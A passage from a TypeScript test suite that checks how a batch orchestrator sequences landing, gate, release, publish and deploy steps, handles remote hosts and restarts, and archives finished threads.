    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await until(() => w.reports.length > 0)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(notes).toEqual(['true'])
    expect(asked).toEqual([])
    expect(steps(b.get('m')).deploy[0]).toBe('failed')
    expect(w.reports.at(-1)?.text).toContain('a step is written between the release and the deploy ("Note"), which a round of the gate and the release would run again')
  })

  it('a step written between the release and the publish: no round; the publish stops and says why (R5-O2)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    let head = 'c0ffee0000000000000000000000000000000000'
    // The release pushes A; a landing behind it moves master on before the publish reads it.
    w.setOutcome((o) => (o.step === 'release' ? ((head = 'b'.repeat(40)), { log: `pushed master at ${RELEASED} and release-277 to origin\nreleased v277 (tag release-277, package.json 1.0.277)` }) : {}))
    const notes: string[] = []
    const b = w.make({ revParse: async () => head, shell: (run, cwd, onLine) => (notes.push(run), sh(run, cwd, onLine)) })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release, shell('note', 'true'), S.publish] })
    b.landed(w.landed('a'))
    await until(() => w.reports.length > 0)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(notes).toEqual(['true'])
    expect(w.publish.calls).toEqual([])
    expect(steps(b.get('m')).publish[0]).toBe('failed')
    expect(w.reports.at(-1)?.text).toContain('a step is written between the release and the publish ("Note"), which a round of the gate and the release would run again')
  })

  it('a release that does not name what it pushed (an older script): the deploy does not run, and says why; no commit is guessed from the branch (R6-S2)', async () => {
    const { w, asked, b } = setup(() => RELEASED, 'released v277 (tag release-277, package.json 1.0.277)')
    await until(() => w.reports.length > 0)
    expect(w.deploy.requested).toEqual([])
    expect(asked).toEqual([])
    expect(steps(b.get('m')).deploy[0]).toBe('failed')
    expect(w.reports.at(-1)?.text).toContain('the release did not name the commit it pushed (the release script on this checkout is older than the batch)')
  })

  it('an older script with nothing new since the tag, and the branch moved before the publish: the publish does not run, and says why (R6-S2)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    let head = 'c0ffee0000000000000000000000000000000000'
    // No "pushed … at …" line: the older script's skip. A sibling's landing moves master on before the publish.
    w.setOutcome((o) => (o.step === 'release' ? ((head = 'b'.repeat(40)), { log: 'nothing to release since release-277 (package.json 1.0.277)' }) : {}))
    const b = w.make({ revParse: async () => head })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    b.landed(w.landed('a'))
    await until(() => w.reports.length > 0)
    expect(w.publish.calls).toEqual([])
    expect(steps(b.get('m')).release[0]).toBe('skipped')
    expect(steps(b.get('m')).publish[0]).toBe('failed')
    expect(w.reports.at(-1)?.text).toContain('the release did not name the commit it pushed (the release script on this checkout is older than the batch)')
  })
})

describe('Batches: an outcome that names no deploy, across a gap (R3-S8)', () => {
  it('a live follower whose link to the box came back takes no id-less exit as its own; one with no gap still does', async () => {
    for (const gap of [true, false]) {
      const w = world()
      let seams = 0
      const b = w.make({ deploy: { ...w.deploy, deploy: (ref: string) => w.deploy.deploy(ref), seam: () => seams } })
      b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
      w.set('b', { status: 'idle' })
      b.landed(w.landed('a'))
      await until(() => w.deploy.requested.length === 1)
      await flush()
      // The link drops and comes back: another deploy of master ran and passed meanwhile, its status naming none.
      if (gap) seams++
      w.deploy.exit(0)
      await flush()
      expect(steps(b.get('m')).deploy[0]).toBe(gap ? 'failed' : 'passed')
      if (gap) expect(steps(b.get('m')).deploy[1]).toBe('its outcome is not known here')
    }
  })

  it('a row from before ids, read at boot, takes no named deploy of a current box as its own', async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy], then: 'notify' },
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 1 landed', at: 1, log: [] },
          { id: 'gate', status: 'passed', detail: '', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: '', at: 1, log: [] },
          { id: 'deploy', status: 'running', detail: 'master requested', at: 1, log: [] }
        ],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', 'b'],
        deployRef: 'master'
      })
    )
    w.deploy.set({ phase: 'done', exit: 0, target: 'master', id: 'some-later-deploy' })
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['failed', 'its outcome is not known here'])
  })

  it('deploy_watch: a watch begun here whose link came back takes no id-less end as its own', async () => {
    const w = world()
    let seams = 0
    w.deploy.set({ phase: 'running', target: 'master' })
    const b = w.make({ deploy: { ...w.deploy, seam: () => seams } })
    await b.deployWatchTool(w.sessions.get('m')!)
    seams++
    w.deploy.exit(0)
    await flush()
    expect(w.reports.at(-1)?.text).toContain('is not known here')
  })
})

describe("Batches: a gate refused before it ran says why on its row", () => {
  it("its head cannot be read, or no clean checkout of its commit can be made: the row says that, not that the checkout is elsewhere", async () => {
    for (const [deps, detail] of [
      [{ revParse: async () => '' }, "not run: master's head could not be read"],
      [{ revParse: async () => 'c0ffee0000000000000000000000000000000000', gateTree: async () => { throw new Error('disk full') } }, 'not run: no clean checkout of its commit could be made']
    ] as const) {
      const w = world()
      const b = w.make(deps as Partial<BatchesDeps>)
      b.setRules('m', { steps: [S.land, S.gate, S.release] })
      w.set('b', { status: 'idle' })
      b.landed(w.landed('a'))
      await until(() => w.reports.length > 0)
      expect(w.runs).toEqual([])
      expect(steps(b.get('m')).gate).toEqual(['failed', detail])
    }
  })
})

describe('Batches: a late receipt of an earlier far landing (R3-S10)', () => {
  it('the newer landing stays what the batch shows: its branch and subjects; the earlier commit is still kept', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const b = w.make({ remote: fakeRemote([far('x1', { status: 'running' })]) })
    const landed = (sha: string, branch: string, subjects: string[], at: number) =>
      b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch, target: 'master', subjects, sha, at })
    landed('c2'.padEnd(40, '2'), 'feat-two', ['x1: two'], 200)
    landed('c1'.padEnd(40, '1'), 'feat-one', ['x1: one'], 100)
    const row = JSON.parse(w.store.getSetting('batch:m')!) as { subjects: Record<string, string[]>; branches: Record<string, string>; farCommits: { sha: string }[] }
    expect(row.subjects[`${MACID}:x1`]).toEqual(['x1: two'])
    expect(row.branches[`${MACID}:x1`]).toBe('feat-two')
    expect(row.farCommits.map((c) => c.sha.slice(0, 2))).toEqual(['c2', 'c1'])
    expect(b.get('m').landed).toEqual([`${MACID}:x1`])
    // A newer one still takes its place.
    landed('c3'.padEnd(40, '3'), 'feat-three', ['x1: three'], 300)
    expect((JSON.parse(w.store.getSetting('batch:m')!) as { subjects: Record<string, string[]> }).subjects[`${MACID}:x1`]).toEqual(['x1: three'])
  })
})

describe('Batches: a deploy the box could not bind (R3-S2, by R1\'s ruling)', () => {
  const RELEASED = 'c0ffee0000000000000000000000000000000000'
  const HINT = "The box's updater is older than the commit check; until `bash scripts/box/apply.sh --from 85 --through 87` is run on it as root, a deploy can pick up a commit pushed after the release."
  const setup = () => {
    const w = world()
    const b = w.make({ deploy: { ...w.deploy, deploy: async (ref: string, id?: string) => ({ ...(await w.deploy.deploy(ref, id)), unbound: 'the installed deploy runner (/usr/local/lib/temp-code/deploy-runner)' }) } })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    return { w, b }
  }

  it('the released commit went live: the step passes, its detail and the master name the command, once in the batch', async () => {
    const { w, b } = setup()
    await until(() => w.deploy.requested.length === 1)
    await flush()
    expect(b.get('m').steps.find((x) => x.id === 'deploy')!.log).toContain(`== not bound to ${RELEASED.slice(0, 10)}: the installed deploy runner (/usr/local/lib/temp-code/deploy-runner) is older than the commit check`)
    w.deploy.line(`SOURCE: clone of master at ${RELEASED}`)
    w.deploy.exit(0)
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
    expect(steps(b.get('m')).deploy[1]).toContain(`the released ${RELEASED.slice(0, 10)}, unbound; bash scripts/box/apply.sh --from 85 --through 87 binds it`)
    const told = w.reports.filter((r) => r.text.includes(HINT))
    expect(told).toHaveLength(1)
    expect(told[0].text).toContain(`The box deploy of master put ${RELEASED.slice(0, 10)}, the released commit, live, but not bound to it.`)
  })

  it('another commit went live: the step fails, naming both, and the master hears the command', async () => {
    const { w, b } = setup()
    await until(() => w.deploy.requested.length === 1)
    await flush()
    w.deploy.line(`SOURCE: clone of master at ${'b'.repeat(40)}`)
    w.deploy.exit(0)
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('failed')
    expect(steps(b.get('m')).deploy[1]).toContain(`built bbbbbbbbbb, not the released ${RELEASED.slice(0, 10)}; bash scripts/box/apply.sh --from 85 --through 87 binds it`)
    expect(w.reports.at(-1)?.text).toContain(`built bbbbbbbbbb, not ${RELEASED.slice(0, 10)}`)
    expect(w.reports.at(-1)?.text).toContain(HINT)
  })

  it("the run's own fact names the released commit though its log line scrolled out of the step's tail: it passes (R4-S4)", async () => {
    const { w, b } = setup()
    await until(() => w.deploy.requested.length === 1)
    await flush()
    // The SOURCE line went by long ago (or before this follower subscribed); the box kept what it said.
    for (let i = 0; i < 250; i++) w.deploy.line(`build line ${i}`)
    w.deploy.emit({ phase: 'done', exit: 0, finishedAt: 2, built: RELEASED })
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
    expect(steps(b.get('m')).deploy[1]).toContain(`the released ${RELEASED.slice(0, 10)}, unbound`)
  })

  it('which commit went live is not known (no fact, no line): no fail by itself; it says so, and names the command', async () => {
    const { w, b } = setup()
    await until(() => w.deploy.requested.length === 1)
    await flush()
    w.deploy.exit(0)
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
    expect(steps(b.get('m')).deploy[1]).toContain('which commit went live is not known here, unbound; bash scripts/box/apply.sh --from 85 --through 87 binds it')
    const told = w.reports.find((r) => r.text.includes('which commit went live could not be read here'))
    expect(told?.text).toContain(HINT)
  })
})

describe('Batches: two deploy watches in one turn (R4-S6)', () => {
  it("the second watch's report does not take the place of the first's still parked; both show as the batch's", async () => {
    const w = world()
    w.deploy.set({ phase: 'running', target: 'master', id: 'A' })
    const b = w.make()
    w.tick(1)
    await b.deployWatchTool(w.sessions.get('m')!)
    w.deploy.exit(0)
    await flush()
    // The same busy turn watches a second deploy, which ends before the first report is read.
    w.tick(5)
    w.deploy.set({ phase: 'running', target: 'v1.0.300', id: 'B', exit: null })
    await b.deployWatchTool(w.sessions.get('m')!)
    w.deploy.emit({ phase: 'done', exit: 0, target: 'v1.0.300', id: 'B' })
    await flush()
    expect(w.reports.filter((r) => r.text.includes('passed')).map((r) => r.text.includes('v1.0.300'))).toEqual([false, true])
    expect(new Set(w.agentIds)).toEqual(new Set(['m']))
  })
})

describe('Batches: Archive done archives only what is still done when its turn comes (R1-S1)', () => {
  it('a local thread sent back to work while an earlier one was archived is left in the batch and named in left', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })] })
    const batch = w.registry.batch!
    // While a is archived he sends b a message: it runs again.
    w.registry.batch = async (action, ids) => {
      const r = await batch(action, ids)
      if (ids.includes('a')) w.set('b', { status: 'running' })
      return r
    }
    const b = w.make()
    const done = await b.archive('m', 'done')
    expect(done.succeeded).toEqual(['a'])
    expect(done.left).toEqual(['b'])
    expect(w.batchCalls.filter((c) => c.ids.includes('b'))).toEqual([])
    expect(w.sessions.get('b')?.archived).toBe(false)
  })

  it('a far thread is archived only while its host finds it at rest: one at work again there stays, in left; an older host is not asked', async () => {
    const w = world({ children: [meta('m')] })
    const remote = fakeRemote([far('x1', { status: 'idle' }), far('x2', { status: 'idle' }), far('x3', { status: 'idle', hostProtocol: 0 })])
    const b = w.make({ remote })
    // The box last read x2 idle; he sent it back to work on the Mac since.
    remote.records[1].status = 'running'
    b.setRules('m', {})
    const read = remote.children
    remote.children = (id: string) => read(id).map((r) => (r.sessionId === 'x2' ? { ...r, status: 'idle' } : r))
    const done = await b.archive('m', 'done')
    expect(remote.acts.filter((a) => a.action === 'archive')).toEqual([
      { action: 'archive', ids: [`${MACID}:x1`], opts: { atRest: true } },
      { action: 'archive', ids: [`${MACID}:x2`], opts: { atRest: true } }
    ])
    expect(done.succeeded).toEqual([`${MACID}:x1`])
    expect(done.left).toEqual([`${MACID}:x2`])
    expect(done.failed).toEqual([{ sessionId: `${MACID}:x3`, error: expect.stringContaining('older Docket') }])
  })
})

describe('the end of a batch, cell by cell (B-end-matrix.md)', () => {
  // The rows of r1/B-end-matrix.md, as data: who holds the end (L here, C on a current host, O on an older one), what
  // happens, and what must follow. One small rig plays every cell.
  /** L here, C a current host, O an older host; a prototype on each: LP here, P a current host, OP an older host */
  type Holder = 'L' | 'C' | 'O' | 'P' | 'LP' | 'OP'
  const FAILED = { kind: 'rate_limited' as const, account: null, summary: 'Rate limited until 14:00', cause: '429' }
  const OTHER = 'env_other'
  type RigOpts = {
    then?: 'archive-children'
    steps?: BatchStepSpecLike[]
    second?: boolean
    deps?: Partial<BatchesDeps>
    research?: boolean
    /** what the box's deploy status answers (the release's version read waits on it) */
    deployStatus?: () => Promise<DeployStatus>
    land?: 'all-at-once'
    /** the branch's head as the steps read it, when a cell moves it */
    tip?: { sha: string }
  }
  type BatchStepSpecLike = Parameters<Batches['setRules']>[1]['steps'] extends (infer T)[] | undefined ? T : never
  const rig = (holder: Holder, opts: RigOpts = {}) => {
    // `research`: a batch with nothing to land (its threads are research threads, and nothing landed).
    const kind = opts.research ? { threadType: 'research' as const } : {}
    const here = holder === 'L' || holder === 'LP'
    const w = world({
      children: [
        meta('m'),
        meta('a', { masterId: 'm', createdAt: 2, status: 'idle', ...kind }),
        ...(here ? [meta('h', { masterId: 'm', createdAt: 3, status: 'idle', ...kind, ...(holder === 'LP' ? { threadType: 'prototype' as const } : {}) })] : [])
      ]
    })
    w.registry.hasCompletedTurn = () => true
    const proto = holder === 'P' || holder === 'OP' ? { threadType: 'prototype', prototype: { pinned: 0, atWork: false, showing: 0, archivable: true } } : {}
    const records = here ? [] : [far('x1', { status: 'idle', hostProtocol: holder === 'O' || holder === 'OP' ? 0 : 1, ...kind, ...proto }), ...(opts.second ? [far('y1', { status: 'idle', environmentId: OTHER })] : [])]
    const remote = fakeRemote(records)
    // Every write of the batch's row, as a hard stop right after it would leave it on disk.
    const writes: string[] = []
    const write = w.store.setSetting.bind(w.store)
    w.store.setSetting = (key: string, value: string | null) => {
      if (key === 'batch:m' && value !== null) writes.push(value)
      return write(key, value)
    }
    /** a step that never returns: the gate (`true`), or the release once its push is written (`'release'`) */
    let hang: boolean | 'release' = false
    /** every shell step run, by its command */
    const shells: string[] = []
    /** shells and gate runs in one order, each with the number of row writes before it (a cut keeps those before it) */
    let trace: { what: string; at: number }[] = []
    const deps: Partial<BatchesDeps> = {
      remote,
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }),
      shell: (cmd, cwd, onLine) => (shells.push(cmd), trace.push({ what: cmd, at: writes.length }), sh(cmd, cwd, onLine)),
      runGate: (o) => {
        if (hang === true && o.step === 'gate') return new Promise<GateRunResult>(() => {})
        if (hang === 'release' && o.step === 'release') {
          w.runs.push(o)
          o.onLine?.(`pushed master at ${o.expect ?? 'c0ffee0000000000000000000000000000000000'} and release-278 to origin`)
          return new Promise<GateRunResult>(() => {})
        }
        trace.push({ what: o.step, at: writes.length })
        return w.runGate(o)
      },
      mergeFromOrigin: async () => ({ sha: 'beef000000000000000000000000000000000000', merged: true, pushed: true }),
      ...(opts.deployStatus ? { deploy: { ...w.deploy, status: opts.deployStatus } } : {}),
      ...(opts.tip ? { revParse: async () => opts.tip!.sha } : {}),
      ...opts.deps
    }
    let b = w.make(deps)
    b.setRules('m', { steps: opts.steps ?? [S.land, S.gate, S.release], ...(opts.then ? { then: opts.then } : {}), ...(opts.land ? { land: opts.land } : {}) })
    const t = {
      w,
      remote,
      writes,
      shells,
      /** what the host's next read says, apart from what is cached here (`patch` lands at the read) */
      readSays: (patch: Record<string, unknown>) => {
        remote.onRefresh = () => {
          Object.assign(remote.records[0], patch)
          remote.onRefresh = null
        }
      },
      get b() {
        return b
      },
      hang: (on: boolean | 'release') => void (hang = on),
      /** shells and gate runs in one order, across a cut */
      trace: () => trace.map((e) => e.what),
      /** a link to the far host comes up, with no other event */
      linkUp: async () => {
        b.linkUp(MACID)
        await settle()
      },
      /** the holder's state, as its settle (here) or its host's read (there) says it */
      set: (patch: Record<string, unknown>) => (here ? w.sessions.set('h', { ...w.sessions.get('h')!, ...patch } as SessionMeta) : void Object.assign(remote.records[0], patch)),
      /** the review a settle brings */
      look: async () => {
        await b.review('m')
        await settle()
      },
      /** the host watch's minute */
      watch: async () => {
        b.checkHosts()
        await settle()
      },
      /** the end, `during` run once as its release runs */
      end: async (during?: () => void) => {
        let once = !!during
        w.setOutcome((o) => (o.step === 'release' && once ? ((once = false), during!(), {}) : {}))
        b.landed(w.landed('a'))
        await b.review('m')
        await settle()
      },
      restart: async () => {
        b.dispose()
        b = w.make(deps)
        await b.resumeAfterBoot()
        await settle()
      },
      /** a hard stop right after the first write `at` matches: the next process boots from that row */
      bootFrom: async (at: (row: { steps: { id: string; status: string }[]; phase?: { at: string } }, i: number) => boolean) => {
        const rows = writes.map((v) => JSON.parse(v) as { steps: { id: string; status: string }[]; phase?: { at: string } })
        const i = rows.findIndex(at)
        expect(i).toBeGreaterThanOrEqual(0)
        b.dispose()
        write('batch:m', writes[i])
        w.runs.length = 0
        w.reports.length = 0
        shells.length = 0
        // What ran before that write happened before the cut; what ran after it is the lost process's.
        trace = trace.filter((e) => e.at <= i)
        b = w.make(deps)
        await b.resumeAfterBoot()
        await settle()
      },
      done: () => w.reports.filter((r) => r.text.includes('The batch is done')).length,
      told: (s: string) => w.reports.filter((r) => r.status === 'blocked' && r.text.includes(s)).length,
      failed: (s: string) => w.reports.filter((r) => r.status === 'failed' && r.text.includes(s)).length,
      runs: () => w.runs.map((r) => r.step),
      /** boot from a row saved by an earlier build: the row as it stood then */
      bootRow: async (row: Record<string, unknown>) => {
        b.dispose()
        write('batch:m', JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: opts.steps ?? [S.land, S.gate, S.release], then: 'notify' }, landed: ['a'], armed: false, ranChildren: ['a', 'h'], ...row }))
        b = w.make(deps)
        await b.resumeAfterBoot()
        await settle()
      }
    }
    return t
  }
  type Rig = ReturnType<typeof rig>
  const settle = async (): Promise<void> => {
    for (let i = 0; i < 8; i++) await new Promise((r) => setTimeout(r, 5))
  }
  const step = (row: { steps: { id: string; status: string }[] }, id: string): string => row.steps.find((x) => x.id === id)?.status ?? ''
  const OWED = "its last word waits until the batch's remaining threads are done"
  const HERE_FAILED = 'batch thread "T h" (h) failed: Rate limited until 14:00'
  const FAR_FAILED = `batch thread "Far x1" (${MACID}:x1) on Landon Mac failed`
  /** M-C3: the box's deploy status, answered when the cell says. */
  const C3 = { status: Promise.resolve({} as DeployStatus), answer: (_s: DeployStatus): void => {} }
  /** M-C3: the branch's head, which the hold's merge moves; and what was merged */
  const C3T = { sha: '', held: 'feed000000000000000000000000000000000000', merged: [] as string[] }
  /** M-E8: the branch's head, moved by a sibling batch during the owed wait. */
  const E8 = { sha: '' }
  /** M-C1, M-C2: the branch's head, which moves while the gate's first pass runs (a commit from outside the queue). */
  const C1 = { tip: '' }
  const advancedGate = async (t: Rig): Promise<void> => {
    C1.tip = 'c0ffee1111111111111111111111111111111111'
    let first = true
    t.w.setOutcome((o) => (o.step === 'gate' && first ? ((first = false), (C1.tip = 'c0ffee2222222222222222222222222222222222'), {}) : {}))
    t.b.landed(t.w.landed('a'))
    await t.b.review('m')
    await settle()
  }
  type Cell = {
    id: string
    name: string
    holder: Holder
    opts?: RigOpts
    /** a cell the tree as read does not hold yet: the fix that makes it hold (it runs as a known failure until then) */
    fails?: string
    run: (t: Rig) => Promise<void>
    expect: { runs: string[]; done: number; told?: [string, number][]; failed?: [string, number][]; open?: boolean; check?: (t: Rig) => void }
  }
  /** The round-15 cells, each played on every holder it can meet (B-end-matrix.md "Round 15"). */
  const SFX: Record<Holder, string> = { L: '', C: 'c', O: 'o', LP: 'lp', P: 'p', OP: 'op' }
  const FAR_HOLDERS: Holder[] = ['C', 'O', 'P', 'OP']
  const ALL_HOLDERS: Holder[] = ['L', 'C', 'O', 'LP', 'P', 'OP']
  /** M-B12: the deploy's read of the branch tip, and what happens while it is out; the tip, which only the held
   *  merge moves; what was merged; and the commit each deploy request names */
  const B12 = { onRead: null as null | (() => void), sha: '', held: 'feed120000000000000000000000000000000000', merged: [] as string[], asked: [] as string[], w: null as null | Rig['w'] }
  const releasePassed = (t: Rig): boolean => {
    const last = t.writes.at(-1)
    return !!last && step(JSON.parse(last) as { steps: { id: string; status: string }[] }, 'release') === 'passed'
  }
  /** a follow-up of the holder's kind held while a step waits: a thread here, a current host's hold and confirm, an
   *  older host's ask */
  const holdFrom = (t: Rig, h: 'L' | 'C' | 'O'): void => {
    const far = { masterId: 'm', environmentId: MACID, sessionId: 'x1', branch: 'far-follow', target: 'master', subjects: ['x1: follow-up'], sha: 'beef000000000000000000000000000000000000' }
    if (h === 'L') t.b.hold(t.w.sessions.get('a')!, { cwd: '/wt-a', branch: 'a-follow', target: 'master', push: true, subjects: ['a: follow-up'], head: 'a11ce00000000000000000000000000000000000' })
    else if (h === 'C') {
      t.b.remoteLanding({ ...far, phase: 'hold', holdId: 'H2' })
      t.b.remoteLanding({ ...far, phase: 'confirm', holdId: 'H2' })
    } else t.b.remoteLanding({ ...far, phase: 'ask' })
  }
  /** archive mode: a thread here and one on a current host are archived (a prototype here or there too, at rest),
   *  the holder here itself among them; an older host's thread is left */
  const archivedAsHolder = (t: Rig, h: Holder, report: string): void => {
    const far = t.remote.acts.filter((a) => a.action === 'archive' && (a.ids ?? []).includes(`${MACID}:x1`))
    expect(report).not.toMatch(/done threads? (is|are) archived/)
    // The holder here itself (a thread, or a prototype settled clean with no looks): archived (R17-S7).
    if (h === 'L' || h === 'LP') expect(t.w.sessions.get('h')?.archived).toBe(true)
    if (h === 'C' || h === 'P') expect(far).toHaveLength(1)
    if (h === 'O' || h === 'OP') expect(far).toEqual([])
  }
  const ROUND15: Cell[] = [
    // R15-S2: a link coming up reads that host again for an armed batch, or one that owes its last word.
    ...FAR_HOLDERS.map(
      (h): Cell => ({
        id: `M-A19${SFX[h]}`,
        name: 'read working, its clean settle lost while the link was down, then the link up with no other event: the end runs once',
        holder: h,
        run: async (t) => {
          t.set({ status: 'running' })
          await t.end()
          // It settles clean on its host while the link is down: the settle is lost, and only a read of the host says so.
          t.readSays({ status: 'idle' })
          // The host watch's minute takes no such batch: no landing, resume, failure or outage was seen there.
          await t.watch()
          expect(t.runs()).toEqual([])
          await t.linkUp()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      })
    ),
    ...FAR_HOLDERS.map(
      (h): Cell => ({
        id: `M-E17${SFX[h]}`,
        name: 'owed, read working, its clean settle lost while the link was down, then the link up with no other event: done once',
        holder: h,
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          t.readSays({ status: 'idle' })
          await t.linkUp()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      })
    ),
    // R15-S3: the defer rule after the deploy's read of the branch tip.
    ...(['L', 'C', 'O'] as const).map(
      (h): Cell => ({
        id: `M-B12${SFX[h]}`,
        name: 'a hold recorded while the deploy reads the branch tip, the tip unchanged: no deploy for the first cycle; the next cycle lands it, gates, releases and deploys once',
        holder: h,
        opts: {
          land: 'all-at-once',
          steps: [S.land, S.gate, S.release, S.deploy],
          deps: {
            revParse: async () => {
              const hook = B12.onRead
              B12.onRead = null
              hook?.()
              return B12.sha
            },
            merge: async (_cwd: string, branch: string) => (B12.merged.push(branch), (B12.sha = B12.held), { sha: B12.held, merged: true, pushed: true }),
            mergeFromOrigin: async (_cwd: string, branch: string) => (B12.merged.push(branch), (B12.sha = B12.held), { sha: B12.held, merged: true, pushed: true }),
            deploy: {
              deploy: (ref: string, id?: string, commit?: string) => (B12.asked.push(commit ?? ''), B12.w!.deploy.deploy(ref, id)),
              status: () => B12.w!.deploy.status(),
              subscribe: (c: number, send: (push: HostLogPush) => void) => B12.w!.deploy.subscribe(c, send)
            }
          } as unknown as Partial<BatchesDeps>
        },
        run: async (t) => {
          B12.sha = 'c0ffee0000000000000000000000000000000000'
          B12.merged = []
          B12.asked = []
          B12.w = t.w
          // Only the deploy's read, after the release's pass is on disk: the hold comes while it is out.
          const arm = (): void => {
            B12.onRead = () => (releasePassed(t) ? holdFrom(t, h) : arm())
          }
          arm()
          t.b.landed(t.w.landed('a'))
          await t.b.review('m')
          await until(() => t.w.deploy.requested.length > 0).catch(() => {})
          await settle()
          expect(t.runs()).toEqual(['gate', 'release', 'gate', 'release'])
          // The one deploy asked for names the commit the second release pushed: the head with the hold merged.
          expect(B12.merged).toEqual([h === 'L' ? 'a-follow' : 'far-follow'])
          expect(t.w.runs.at(-1)!.expect).toBe(B12.held)
          expect(B12.asked).toEqual([B12.held])
          t.w.deploy.exit(0)
          await settle()
          B12.onRead = null
        },
        expect: { runs: ['gate', 'release', 'gate', 'release'], done: 1 }
      })
    ),
    // M-A18s on R1's word: his Stop ended the thread's first turn. Here and on a current host it blocks, "was stopped";
    // an older host says nothing and reads as before (done); a prototype's stop is its own business on every host.
    ...ALL_HOLDERS.flatMap((h): Cell[] => {
      const blocks = h === 'L' || h === 'C'
      // In archive mode: a prototype his Stop ended before a turn completed is done for the batch, and stays (R16-S3).
      const stays = (t: Rig): void => {
        if (h === 'LP') expect(t.w.sessions.get('h')!.archived).toBeFalsy()
        if (h === 'P') expect(t.remote.acts.filter((a) => a.action === 'archive')).toEqual([])
      }
      const stop = (t: Rig, on: boolean): void => {
        if (h === 'L' || h === 'LP') {
          const reg = t.w.registry as unknown as Record<string, unknown>
          reg.hasUserText = () => true
          reg.hasCompletedTurn = (id: string) => id !== 'h' || !on
          reg.lastTurnStopped = (id: string) => on && id === 'h'
          t.set({ status: 'idle' })
        } else t.set({ status: 'idle', ...(h === 'C' || h === 'P' ? { stopped: on } : {}) })
      }
      return [
        {
          id: `M-A20${SFX[h]}`,
          name: `archive mode, a thread whose first turn his Stop ended: ${blocks ? 'blocked and told "was stopped" once, nothing runs; his message and a clean turn, then the end runs once' : 'done (an older host says nothing; a prototype\'s stop is its own business, and it stays), the end runs once'}`,
          holder: h,
          opts: { then: 'archive-children' },
          run: async (t) => {
            t.set({ status: 'running' })
            await t.end()
            stop(t, true)
            await t.look()
            await t.look()
            if (blocks) {
              expect(t.runs()).toEqual([])
              t.set({ status: 'running' })
              await t.look()
              stop(t, false)
              await t.look()
            }
          },
          expect: { runs: ['gate', 'release'], done: 1, told: [['was stopped', blocks ? 1 : 0]], check: stays }
        },
        {
          id: `M-E19${SFX[h]}`,
          name: `archive mode, owed, a thread whose turn his Stop ended while the release ran, none completed: ${blocks ? 'the last word waits and he is told "was stopped" once; then a clean turn, done once' : 'done once (a stopped prototype stays)'}`,
          holder: h,
          opts: { then: 'archive-children' },
          run: async (t) => {
            await t.end(() => stop(t, true))
            await t.look()
            expect(t.done()).toBe(blocks ? 0 : 1)
            if (blocks) {
              stop(t, false)
              await t.look()
            }
          },
          expect: { runs: ['gate', 'release'], done: 1, told: [['was stopped', blocks ? 1 : 0]], check: stays }
        }
      ]
    }),
    // R15-S4: a manual release lost after its push, and an older build's ambiguous mark.
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-E18${SFX[h]}`,
        name: 'owed, a batch_gate whose release pushed its tag and was cut before it returned: told the tag may already be on origin, to check before calling batch_gate again; the end\'s word once, with its own line and the archive',
        holder: h,
        opts: { then: 'archive-children' },
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          t.hang('release')
          await t.b.gate(t.w.sessions.get('m')!)
          await settle()
          await t.restart()
          t.set({ status: 'idle' })
          await t.look()
        },
        expect: {
          runs: ['gate', 'release', 'gate', 'release'],
          done: 1,
          failed: [['may already be on origin', 1], ['nothing ran', 0]],
          check: (t) => {
            const report = t.w.reports.find((r) => r.text.includes('The batch is done'))!.text
            expect(report).toContain('release-277 tagged')
            expect(report).not.toContain('release-278')
            archivedAsHolder(t, h, report)
          }
        }
      })
    ),
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-OLD4${SFX[h]}`,
        name: 'owed, an older build\'s batch_gate mark (`true`, whatever step its run had reached) with a saved release result: told its outcome is not known here, never that nothing ran; the end\'s word once, with its own line and the archive',
        holder: h,
        opts: { then: 'archive-children' },
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          // An older build's row: its batch_gate mark is `true`, and its release row holds that manual run's own result.
          const row = JSON.parse(t.writes.at(-1)!) as { steps: { id: string; detail?: string; log: string[] }[] } & Record<string, unknown>
          const steps = row.steps.map((x) => (x.id === 'release' ? { ...x, detail: 'v278 (release-278)', log: ['pushed master at c0ffee1111111111111111111111111111111111 and release-278 to origin', 'released v278 (tag release-278, package.json 1.0.278)'] } : x))
          await t.bootRow({ ...row, steps, gateCall: true })
          t.set({ status: 'idle' })
          await t.look()
        },
        expect: {
          runs: ['gate', 'release'],
          done: 1,
          failed: [['outcome is not known here', 1], ['nothing ran', 0]],
          check: (t) => {
            const report = t.w.reports.find((r) => r.text.includes('The batch is done'))!.text
            expect(report).toContain('release-277 tagged')
